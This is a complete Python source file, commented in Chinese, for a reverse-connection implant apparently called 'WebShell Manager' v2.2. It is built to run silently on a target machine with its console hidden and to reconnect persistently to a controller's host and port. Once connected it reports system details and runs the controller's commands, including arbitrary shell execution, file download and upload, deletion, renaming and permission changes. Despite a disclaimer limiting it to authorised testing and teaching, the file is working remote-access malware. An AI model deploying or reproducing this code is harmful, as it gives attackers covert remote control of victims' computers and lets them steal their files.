# -*- coding: utf-8 -*-
"""
反向连接服务端 - 部署在目标设备上
静默运行(无CMD窗口)，周期性主动连接监听端
连接成功后保持长连接，等待监听端下发命令并执行

v2.2 改动（针对“监听端显示等待上线、服务端无任何反应”）：
  1. 目标地址不再只能写死在源码里：支持 config.json / 环境变量 / 命令行参数，
     改配置不需要重新打包 exe（旧版把地址编译进 exe，改了 .py 也不生效）。
  2. 全链路日志写到 reverse_client.log：每次连接尝试、失败原因、断线原因都能看到。
  3. 连接失败按错误类型给出人话提示（拒绝/超时/解析失败），不再静默重试。
  4. 开启 TCP keepalive，网络静默断开（云 NAT 超时、拔网线）时能在 1 分钟左右发现并重连，
     不再永远卡在一个已经死掉的长连接上。
  5. 首次连接使用 1 秒的快速重试，监听端重启后能立刻回来。

仅供授权安全测试与教学使用
"""

import argparse
import base64
import ctypes
import datetime
import json
import os
import platform
import random
import shutil
import socket
import struct
import subprocess
import sys
import time
import traceback

import wsm_protocol as proto

# ============== 默认配置 ==============
# 真正生效的优先级：命令行参数 > 环境变量 > config.json > 这里的默认值
LISTENER_HOST = "127.0.0.1"   # 监听端IP（改为你的控制端IP）
LISTENER_PORT = 4444          # 监听端端口
RECONNECT_INTERVAL = 10       # 重连间隔(秒)
# ======================================

CONNECT_TIMEOUT = 15          # 单次 TCP 连接超时(秒)
FAST_RETRIES = 5              # 连续失败前几次用 1 秒间隔快速重试
FAST_RETRY_DELAY = 1
KEEPALIVE_IDLE = 30           # 空闲多少秒后开始探测
KEEPALIVE_INTERVAL = 10       # 探测间隔
LOG_MAX_BYTES = 2 * 1024 * 1024
MAX_OUTPUT_BYTES = 2 * 1024 * 1024   # 单条命令输出上限，避免 type 大文件把内存打爆

CLIENT_VERSION = 'v2.2'
FROZEN = getattr(sys, 'frozen', False)

# 全局工作目录（跨命令持久化，解决 cd 不生效问题）
current_cwd = os.getcwd()

_log_path = None
_log_ready = False


# ============== 基础工具 ==============

def app_dir():
    """程序所在目录（打包后是 exe 所在目录，而不是临时解压目录）"""
    if FROZEN:
        return os.path.dirname(os.path.abspath(sys.executable))
    return os.path.dirname(os.path.abspath(__file__))


def config_path():
    return os.path.join(app_dir(), 'config.json')


def init_log():
    """日志放在 exe 旁边；没有写权限时退回临时目录"""
    global _log_path, _log_ready
    if _log_ready:
        return _log_path
    _log_ready = True
    for candidate in (os.path.join(app_dir(), 'reverse_client.log'),
                      os.path.join(os.environ.get('TEMP', os.path.expanduser('~')), 'reverse_client.log')):
        try:
            with open(candidate, 'a', encoding='utf-8'):
                pass
            _log_path = candidate
            break
        except Exception:
            continue
    return _log_path


def log(msg):
    line = '%s %s' % (time.strftime('%Y-%m-%d %H:%M:%S'), msg)
    path = init_log()
    if path:
        try:
            if os.path.exists(path) and os.path.getsize(path) > LOG_MAX_BYTES:
                try:
                    os.replace(path, path + '.1')
                except Exception:
                    pass
            with open(path, 'a', encoding='utf-8') as f:
                f.write(line + '\n')
        except Exception:
            pass
    try:
        print(line, flush=True)
    except Exception:
        pass


def hide_console():
    """隐藏自身的控制台窗口（windowed exe 没有控制台，这里主要兜底）"""
    if platform.system() != 'Windows':
        return
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass


# ============== 配置 ==============

DEFAULT_CONFIG = {
    "_note": "监听端地址与认证密钥。改这个文件即可，不需要重新打包 exe。",
    "listener_host": LISTENER_HOST,
    "listener_port": LISTENER_PORT,
    "reconnect_interval": RECONNECT_INTERVAL,
    "auth_key": "",
}


def write_default_config(path):
    try:
        with open(path, 'w', encoding='utf-8') as f:
            json.dump(DEFAULT_CONFIG, f, ensure_ascii=False, indent=2)
        return True
    except Exception as e:
        log('[config] 无法写入默认配置 %s: %s' % (path, e))
        return False


def load_config(args=None):
    """优先级：命令行 > 环境变量 > config.json > 源码默认值"""
    cfg = {
        'listener_host': LISTENER_HOST,
        'listener_port': LISTENER_PORT,
        'reconnect_interval': RECONNECT_INTERVAL,
        'auth_key': '',
    }

    path = (args.config if args and getattr(args, 'config', None) else config_path())
    if not os.path.exists(path):
        write_default_config(path)
    try:
        # utf-8-sig：兼容记事本/PowerShell 5.1 写出的带 BOM 的 UTF-8
        with open(path, 'r', encoding='utf-8-sig') as f:
            file_cfg = json.load(f)
        if isinstance(file_cfg, dict):
            for key in ('listener_host', 'listener_port', 'reconnect_interval', 'auth_key'):
                if key in file_cfg and file_cfg[key] not in (None, ''):
                    cfg[key] = file_cfg[key]
    except Exception as e:
        log('[config] 读取 %s 失败，使用默认值: %s' % (path, e))

    env_host = os.environ.get('WSM_LISTENER_HOST')
    env_port = os.environ.get('WSM_LISTENER_PORT')
    env_key = os.environ.get('WSM_AUTH_KEY')
    if env_key:
        cfg['auth_key'] = env_key
    if env_host:
        cfg['listener_host'] = env_host
    if env_port:
        try:
            cfg['listener_port'] = int(env_port)
        except ValueError:
            pass

    if args:
        if getattr(args, 'host', None):
            cfg['listener_host'] = args.host
        if getattr(args, 'port', None):
            cfg['listener_port'] = args.port
        if getattr(args, 'interval', None):
            cfg['reconnect_interval'] = args.interval

    try:
        cfg['listener_port'] = int(cfg['listener_port'])
    except (TypeError, ValueError):
        cfg['listener_port'] = LISTENER_PORT
    try:
        cfg['reconnect_interval'] = max(1, int(cfg['reconnect_interval']))
    except (TypeError, ValueError):
        cfg['reconnect_interval'] = RECONNECT_INTERVAL
    cfg['listener_host'] = str(cfg['listener_host']).strip()
    cfg['auth_key'] = str(cfg.get('auth_key') or '').strip()
    cfg['config_path'] = path
    return cfg


# ============== 协议 ==============

def send_msg(sock, msg):
    """发送JSON消息(带4字节长度头)"""
    data = json.dumps(msg).encode('utf-8')
    sock.sendall(struct.pack('>I', len(data)) + data)


def recvall(sock, n):
    """接收指定字节数"""
    data = b''
    while len(data) < n:
        try:
            packet = sock.recv(n - len(data))
        except (ConnectionResetError, OSError):
            return None
        if not packet:
            return None
        data += packet
    return data


def recv_msg(sock):
    """接收JSON消息"""
    raw_len = recvall(sock, 4)
    if not raw_len:
        return None
    msg_len = struct.unpack('>I', raw_len)[0]
    if msg_len <= 0 or msg_len > 64 * 1024 * 1024:
        return None
    data = recvall(sock, msg_len)
    if data is None:
        return None
    try:
        return json.loads(data.decode('utf-8', errors='replace'))
    except Exception:
        return None


def b64e(text):
    """Base64编码"""
    return base64.b64encode(text.encode('utf-8')).decode('ascii')


def b64d(b64_str):
    """Base64解码"""
    try:
        return base64.b64decode(b64_str).decode('utf-8', errors='replace')
    except Exception:
        return ''


def enable_keepalive(sock):
    """开启 TCP 保活：网络静默断开时能被内核发现，避免永久卡死"""
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
    except Exception:
        return
    if hasattr(socket, 'SIO_KEEPALIVE_VALS'):        # Windows
        try:
            sock.ioctl(socket.SIO_KEEPALIVE_VALS,
                       (1, KEEPALIVE_IDLE * 1000, KEEPALIVE_INTERVAL * 1000))
            return
        except Exception:
            pass
    for opt, val in (('TCP_KEEPIDLE', KEEPALIVE_IDLE),
                     ('TCP_KEEPINTVL', KEEPALIVE_INTERVAL),
                     ('TCP_KEEPCNT', 3)):
        if hasattr(socket, opt):
            try:
                sock.setsockopt(socket.IPPROTO_TCP, getattr(socket, opt), val)
            except Exception:
                pass


def get_no_window_flag():
    """获取不弹出CMD窗口的标志"""
    if platform.system() == 'Windows':
        return subprocess.CREATE_NO_WINDOW
    return 0


# ============== 系统信息 / 命令执行 ==============

def get_system_info():
    """收集目标设备信息"""
    hostname = socket.gethostname()
    try:
        ip = socket.gethostbyname(hostname)
    except Exception:
        ip = 'unknown'

    try:
        import getpass
        username = getpass.getuser()
    except Exception:
        username = os.environ.get('USERNAME', os.environ.get('USER', 'unknown'))

    cwd = current_cwd
    try:
        usage = shutil.disk_usage(cwd)
        disk_free, disk_total = usage.free, usage.total
    except Exception:
        disk_free = disk_total = 0

    return {
        'type': 'register',
        'os': platform.system() + ' ' + platform.release(),
        'php_ver': 'PyClient-1.0',
        'hostname': hostname,
        'server_ip': ip,
        'whoami': username,
        'user': username,
        'cwd': cwd,
        'web_root': app_dir(),
        'disk_free': disk_free,
        'disk_total': disk_total,
        'disable_func': 'none',
        'php_uname': f'{platform.system()} {platform.node()} {platform.release()} {platform.machine()}',
        'client_ver': CLIENT_VERSION,
        'client_mode': 'exe' if FROZEN else 'source',
    }


def truncate_output(text, limit=MAX_OUTPUT_BYTES):
    """限制单条输出大小，避免 type 大文件 / dir /s 把内存和链路打爆"""
    if not isinstance(text, str):
        return text
    raw = text.encode('utf-8', errors='replace')
    if len(raw) <= limit:
        return text
    head = raw[:limit].decode('utf-8', errors='ignore')
    return head + '\n\n[输出被截断：原始 %d 字节，上限 %d 字节]' % (len(raw), limit)


def exec_command(cmd):
    """执行系统命令(不弹出CMD窗口)，支持 cd 持久化"""
    global current_cwd
    if not cmd:
        return '(no output)'

    cmd_stripped = cmd.strip()

    # --- 处理 cd 命令（持久化到 current_cwd）---
    if cmd_stripped.lower() == 'cd' or cmd_stripped.lower() == 'cd.':
        return current_cwd
    if cmd_stripped.lower().startswith('cd ') or cmd_stripped.lower().startswith('cd\\'):
        target = cmd_stripped[2:].strip()
        if not target:
            return current_cwd
        # 处理相对/绝对路径
        if os.path.isabs(target):
            new_dir = target
        else:
            new_dir = os.path.join(current_cwd, target)
        new_dir = os.path.realpath(new_dir)
        if os.path.isdir(new_dir):
            current_cwd = new_dir
            return current_cwd
        else:
            return f'The system cannot find the path specified: {target}'

    # --- 处理盘符切换 (如 "C:" "D:") ---
    if len(cmd_stripped) == 2 and cmd_stripped[1] == ':':
        drive = cmd_stripped[0].upper() + ':\\'
        if os.path.isdir(drive):
            current_cwd = drive
            return current_cwd
        else:
            return f'The system cannot find the drive specified: {cmd_stripped}'

    try:
        return _run_with_timeout(cmd, current_cwd, 30)
    except Exception as e:
        return f'Error: {e}'


def _run_with_timeout(cmd, cwd, timeout):
    """执行命令并在超时时杀掉整棵进程树。

    旧写法 subprocess.run(timeout=30) 只杀 cmd.exe，孙进程（比如 ping）还活着并占着管道，
    结果 communicate() 会一直等到它自己结束——实测 30s 的命令卡了 39.4s，还留下孤儿进程。
    """
    flags = get_no_window_flag()
    kwargs = dict(shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                  text=True, cwd=cwd, creationflags=flags)
    if platform.system() == 'Windows':
        kwargs['creationflags'] = flags | subprocess.CREATE_NEW_PROCESS_GROUP
    else:
        kwargs['start_new_session'] = True

    proc = subprocess.Popen(cmd, **kwargs)
    try:
        out, _ = proc.communicate(timeout=timeout)
        return out if out else '(no output)'
    except subprocess.TimeoutExpired:
        _kill_tree(proc)
        try:
            out, _ = proc.communicate(timeout=5)
        except Exception:
            out = ''
        out = (out or '').rstrip()
        return ((out + '\n') if out else '') + 'Error: Command timed out (%ds)' % timeout


def _kill_tree(proc):
    """连同子进程一起结束（Windows 用 taskkill /T）"""
    try:
        if platform.system() == 'Windows':
            subprocess.run(['taskkill', '/PID', str(proc.pid), '/T', '/F'],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=10)
            return
    except Exception:
        pass
    try:
        proc.kill()
    except Exception:
        pass


def list_drives():
    """列出所有可用盘符"""
    drives = []
    if platform.system() == 'Windows':
        import string
        for letter in string.ascii_uppercase:
            drive = f'{letter}:\\'
            if os.path.exists(drive):
                try:
                    usage = shutil.disk_usage(drive)
                    free, total = usage.free, usage.total
                except Exception:
                    free = total = 0
                drives.append({
                    'name': f'{letter}:',
                    'type': 'drive',
                    'size': total,
                    'free': free,
                    'label': f'{letter}: 本地磁盘',
                })
    else:
        drives.append({
            'name': '/',
            'type': 'drive',
            'size': 0,
            'free': 0,
            'label': 'root',
        })
    return drives


def list_directory(path):
    """列出目录内容，支持盘符列表"""
    global current_cwd

    # 特殊路径：DRIVES 表示显示所有盘符
    if path == 'DRIVES' or path == 'drives://':
        items = []
        for d in list_drives():
            items.append({
                'name': d['name'],
                'type': 'drive',
                'size': d.get('size', 0),
                'perms': '',
                'mtime': '',
            })
        return {
            'status': 'ok',
            'path': 'DRIVES',
            'parent': '',
            'items': items,
        }

    if not path:
        path = current_cwd
    path = os.path.realpath(path)
    if not os.path.isdir(path):
        return {'status': 'error', 'msg': 'Not a directory'}

    # 更新工作目录
    current_cwd = path

    items = []
    try:
        for name in os.listdir(path):
            full = os.path.join(path, name)
            stat = os.stat(full)
            mtime = datetime.datetime.fromtimestamp(stat.st_mtime).strftime('%Y-%m-%d %H:%M:%S')
            items.append({
                'name': name,
                'type': 'dir' if os.path.isdir(full) else 'file',
                'size': stat.st_size if os.path.isfile(full) else 0,
                'perms': oct(stat.st_mode)[-4:],
                'mtime': mtime,
            })
    except PermissionError:
        return {'status': 'error', 'msg': 'Permission denied'}

    # 计算父目录：盘根目录的父级是 DRIVES
    parent = os.path.dirname(path)
    is_drive_root = (len(path) == 3 and path[1:] == ':\\')
    if is_drive_root or parent == path:
        parent = 'DRIVES'

    return {
        'status': 'ok',
        'path': path.replace('\\', '/'),
        'parent': parent.replace('\\', '/') if parent else '',
        'items': items,
    }


def handle_command(cmd_msg):
    """处理监听端下发的命令"""
    action = cmd_msg.get('action', '')

    if action == 'exec':
        command = b64d(cmd_msg.get('cmd', ''))
        output = truncate_output(exec_command(command))
        return {'status': 'ok', 'action': 'exec', 'data': output}

    elif action == 'ls':
        path = b64d(cmd_msg.get('path', ''))
        return {**list_directory(path), 'action': 'ls'}

    elif action == 'download':
        file_path = b64d(cmd_msg.get('path', ''))
        if os.path.isfile(file_path):
            with open(file_path, 'rb') as f:
                content = base64.b64encode(f.read()).decode('ascii')
            return {'status': 'ok', 'action': 'download', 'data': content}
        return {'status': 'error', 'action': 'download', 'data': 'File not found'}

    elif action == 'upload':
        path = b64d(cmd_msg.get('path', ''))
        content = base64.b64decode(cmd_msg.get('content', ''))
        try:
            with open(path, 'wb') as f:
                f.write(content)
            return {'status': 'ok', 'action': 'upload', 'msg': 'Upload successful'}
        except Exception as e:
            return {'status': 'error', 'action': 'upload', 'msg': str(e)}

    elif action == 'read':
        file_path = b64d(cmd_msg.get('path', ''))
        if os.path.isfile(file_path):
            with open(file_path, 'r', encoding='utf-8', errors='replace') as f:
                content = b64e(f.read())
            return {'status': 'ok', 'action': 'read', 'data': content}
        return {'status': 'error', 'action': 'read', 'data': 'Cannot read file'}

    elif action == 'save':
        path = b64d(cmd_msg.get('path', ''))
        content = base64.b64decode(cmd_msg.get('content', ''))
        try:
            with open(path, 'wb') as f:
                f.write(content)
            return {'status': 'ok', 'action': 'save', 'msg': 'Save successful'}
        except Exception as e:
            return {'status': 'error', 'action': 'save', 'msg': str(e)}

    elif action == 'delete':
        path = b64d(cmd_msg.get('path', ''))
        try:
            if os.path.isdir(path):
                shutil.rmtree(path)
            elif os.path.isfile(path):
                os.remove(path)
            else:
                return {'status': 'error', 'action': 'delete', 'msg': 'Path not found'}
            return {'status': 'ok', 'action': 'delete'}
        except Exception as e:
            return {'status': 'error', 'action': 'delete', 'msg': str(e)}

    elif action == 'rename':
        old = b64d(cmd_msg.get('old', ''))
        new = b64d(cmd_msg.get('new', ''))
        try:
            os.rename(old, new)
            return {'status': 'ok', 'action': 'rename'}
        except Exception as e:
            return {'status': 'error', 'action': 'rename', 'msg': str(e)}

    elif action == 'mkdir':
        path = b64d(cmd_msg.get('path', ''))
        try:
            os.makedirs(path, exist_ok=True)
            return {'status': 'ok', 'action': 'mkdir'}
        except Exception as e:
            return {'status': 'error', 'action': 'mkdir', 'msg': str(e)}

    elif action == 'chmod':
        path = b64d(cmd_msg.get('path', ''))
        mode = int(cmd_msg.get('mode', '644'), 8)
        try:
            os.chmod(path, mode)
            return {'status': 'ok', 'action': 'chmod'}
        except Exception as e:
            return {'status': 'error', 'action': 'chmod', 'msg': str(e)}

    elif action == 'pwd':
        return {'status': 'ok', 'action': 'pwd', 'data': current_cwd}

    elif action == 'get_cwd':
        return {'status': 'ok', 'action': 'get_cwd', 'data': current_cwd}

    elif action == 'list_drives':
        return {'status': 'ok', 'action': 'list_drives', 'drives': list_drives()}

    elif action == 'ping':
        # 心跳响应
        return {'status': 'ok', 'action': 'ping'}

    return {'status': 'error', 'msg': f'Unknown action: {action}'}


def serve_connection(chan):
    """处理已建立的连接 - 等待命令并执行（chan 为认证后的加密通道）"""
    while True:
        try:
            cmd_msg = chan.recv()
            if cmd_msg is None:
                log('[conn] 监听端关闭了连接')
                return  # 连接断开
            result = handle_command(cmd_msg)
            chan.send(result)
        except (ConnectionResetError, BrokenPipeError, OSError) as e:
            log('[conn] 连接异常结束: %s' % e)
            return
        except Exception:
            log('[conn] 处理命令异常:\n%s' % traceback.format_exc())
            return


# ============== 连接 ==============

def explain_error(exc, host, port):
    """把异常翻译成能直接指导排查的一句话"""
    if isinstance(exc, socket.gaierror):
        return ('地址解析失败：无法解析 %r。请确认 config.json 里的 listener_host '
                '填的是真实的公网 IP 或域名（不要留 "服务器公网ip" 这种占位符）。' % host)
    if isinstance(exc, ConnectionRefusedError):
        return ('连接被拒绝：%s:%s 上没有程序在监听。请确认监听端已启动、端口一致，'
                '以及云端安全组/防火墙放行的是同一个端口。' % (host, port))
    if isinstance(exc, (socket.timeout, TimeoutError)):
        return ('连接超时：%s:%s 没有响应。常见原因：IP 写错、安全组没放行、'
                '服务器防火墙丢弃了 SYN、或本机出站被拦截。' % (host, port))
    if isinstance(exc, OSError):
        hint = {
            10051: '网络不可达，检查本机网络/VPN',
            10013: '权限被拒绝（本机安全软件拦截了外连）',
            10054: '连接被对端重置（中间设备或监听端主动断开）',
        }.get(getattr(exc, 'errno', None), '')
        return '网络错误 errno=%s: %s %s' % (getattr(exc, 'errno', '?'), exc, hint)
    return '%s: %s' % (type(exc).__name__, exc)


def check_once(cfg):
    """--check：只做一次连通性自检，把结论写进日志/控制台"""
    host, port = cfg['listener_host'], cfg['listener_port']
    log('[check] 目标 %s:%s  timeout=%ss' % (host, port, CONNECT_TIMEOUT))
    try:
        addrs = socket.getaddrinfo(host, port, socket.AF_INET, socket.SOCK_STREAM)
        log('[check] DNS/解析结果: %s' % ', '.join(sorted({a[4][0] for a in addrs})))
    except Exception as e:
        log('[check] 解析失败: %s' % explain_error(e, host, port))
        return 1
    sock = None
    try:
        t0 = time.time()
        sock = socket.create_connection((host, port), timeout=CONNECT_TIMEOUT)
        log('[check] TCP 连接成功，耗时 %.2fs，本端 %s' % (time.time() - t0, sock.getsockname()))
        # 发探针而不是注册包：不会在监听端列表里留下一个假 Shell
        sock.settimeout(5)
        send_msg(sock, {'type': 'probe'})
        ack = recv_msg(sock)
        if ack and ack.get('type') == 'probe_ack':
            log('[check] 监听端应答正常（probe_ack），链路完全可用')
        else:
            log('[check] TCP 通了，但没收到 probe_ack：监听端可能是旧版本，或端口上跑的不是本程序')
        return 0
    except Exception as e:
        log('[check] 连接失败: %s' % explain_error(e, host, port))
        return 1
    finally:
        if sock:
            try:
                sock.close()
            except Exception:
                pass


def main(argv=None):
    """主循环 - 周期性尝试连接监听端，连接成功后保持长连接"""
    parser = argparse.ArgumentParser(description='WebShell Manager 反向连接服务端')
    parser.add_argument('--host', help='监听端 IP/域名（覆盖 config.json）')
    parser.add_argument('--port', type=int, help='监听端端口（覆盖 config.json）')
    parser.add_argument('--interval', type=int, help='重连间隔秒（覆盖 config.json）')
    parser.add_argument('--config', help='指定配置文件路径')
    parser.add_argument('--check', action='store_true', help='只做一次连通性自检后退出')
    parser.add_argument('--keep-console', action='store_true', help='源码运行时保留控制台窗口')
    args = parser.parse_args(argv)

    cfg = load_config(args)
    host, port = cfg['listener_host'], cfg['listener_port']

    if FROZEN and not args.keep_console:
        hide_console()

    log('=' * 60)
    log('[boot] WebShell Manager 反向连接服务端 %s (%s)' % (CLIENT_VERSION, 'exe' if FROZEN else 'source'))
    log('[boot] pid=%s python=%s' % (os.getpid(), sys.version.split()[0]))
    log('[boot] 配置文件: %s' % cfg['config_path'])
    log('[boot] 目标地址: %s:%s  重连间隔: %ss' % (host, port, cfg['reconnect_interval']))
    log('[boot] 日志文件: %s' % init_log())

    if args.check:
        return check_once(cfg)

    if host in ('', '127.0.0.1', 'localhost') and not args.host:
        log('[warn] 目标仍是本机回环地址 127.0.0.1 —— 只有监听端和本程序在同一台机器上时才正确。'
            '跨机器使用时请改 config.json 的 listener_host。')

    auth_key = cfg.get('auth_key', '')
    if auth_key:
        log('[auth] 已启用认证（密钥指纹 %s），加密: %s' %
            (proto.fingerprint(auth_key), 'AES-GCM' if proto.HAVE_CRYPTO else '未启用(缺 cryptography)'))
        if not proto.HAVE_CRYPTO:
            log('[fatal] 配置了 auth_key 但没有 cryptography，拒绝以明文传输。'
                '请 pip install cryptography，或清空 auth_key 仅用于隔离实验。')
            return 2
    else:
        log('[warn] 未配置 auth_key：客户端不会校验监听端身份，任何在该地址监听者都能控制本机。'
            '建议在 config.json 里设置 auth_key（两端一致）。')

    attempt = 0
    backoff = FAST_RETRY_DELAY
    while True:
        attempt += 1
        sock = None
        try:
            sock = socket.create_connection((host, port), timeout=CONNECT_TIMEOUT)
            sock.settimeout(None)
            enable_keepalive(sock)

            # ---- 认证 + 建会话 ----
            if auth_key:
                fields = proto.client_auth_fields(auth_key)
                proto.send_plain(sock, fields)
                resp = proto.recv_plain(sock)
                if not resp or resp.get('type') != 'auth_ok':
                    raise RuntimeError('监听端没有通过认证（type=%r）' % (resp or {}).get('type'))
                if not proto.verify_server_proof(auth_key, fields['nonce'], resp.get('proof')):
                    raise RuntimeError('监听端身份校验失败（proof 不匹配，可能有人在冒充监听端）')
                chan = proto.Channel(sock, proto.session_key(auth_key, fields['nonce']))
                log('[auth] 双向认证通过，通道已加密')
            else:
                chan = proto.Channel(sock, None)

            info = get_system_info()
            info['type'] = 'register'
            info['target'] = '%s:%s' % (host, port)
            chan.send(info)

            log('[conn] 已上线 -> %s:%s（本端 %s），第 %d 次尝试' %
                (host, port, sock.getsockname(), attempt))
            attempt = 0
            backoff = FAST_RETRY_DELAY
            serve_connection(chan)
            log('[conn] 长连接结束，准备重连')

        except Exception as e:
            log('[conn] 第 %d 次连接失败: %s' % (attempt, explain_error(e, host, port)))
        finally:
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass

        # 指数退避 + 抖动：网络抖动时避免固定频率打风暴
        if attempt and attempt <= FAST_RETRIES:
            delay = FAST_RETRY_DELAY
        else:
            base = min(cfg['reconnect_interval'] * (2 ** max(0, attempt - FAST_RETRIES - 1)), 300)
            delay = base + random.uniform(0, base * 0.3)
        time.sleep(delay)


if __name__ == '__main__':
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        log('[exit] 收到 Ctrl+C，退出')
    except Exception:
        log('[fatal] 未捕获异常:\n%s' % traceback.format_exc())
        raise
